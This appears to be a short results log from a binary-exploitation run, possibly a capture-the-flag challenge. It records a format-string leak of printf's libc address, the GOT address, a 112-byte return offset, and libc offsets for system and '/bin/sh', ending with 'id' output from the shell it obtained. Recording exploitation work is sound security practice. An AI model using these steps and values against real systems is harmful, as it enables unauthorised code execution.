started_at: 1796177031.968819113
shell_at: 1796177093.700258449

failed_attempts_before_success: 0

notes:
- One run aborted before delivering the stage-2 payload due to a bug in my
  leak-parsing code (it looked for the "Leak> " banner in a buffer where the
  banner had already been consumed). No numeric value was wrong; the already
  leaked printf address (0xf7d8c440, low nibble 0x440 == printf offset low
  nibble) was correct. Fixed the parser only, then the exploit succeeded.
- Failed exploit attempts with a changed numeric value: none.

final_values:
- format parameter: 8   (%8$s -> buffer[4..7]; buffer begins at arg 7)
- printf@GOT: 0x0804c004
- buffer->ret offset: 112 (0x6c + 4)
- libc offsets: printf 0x5c440, system 0x53d20, /bin/sh 0x1cb167, exit 0x402f0
- runtime (successful run): printf@libc 0xf7ce0440, libc base 0xf7c84000,
  system 0xf7cd7d20, /bin/sh 0xf7e4f167

final_id_output:
uid=1000(r1muru) gid=1000(r1muru) groups=1000(r1muru),4(adm),24(cdrom),27(sudo),30(dip),46(plugdev),100(users),106(docker)
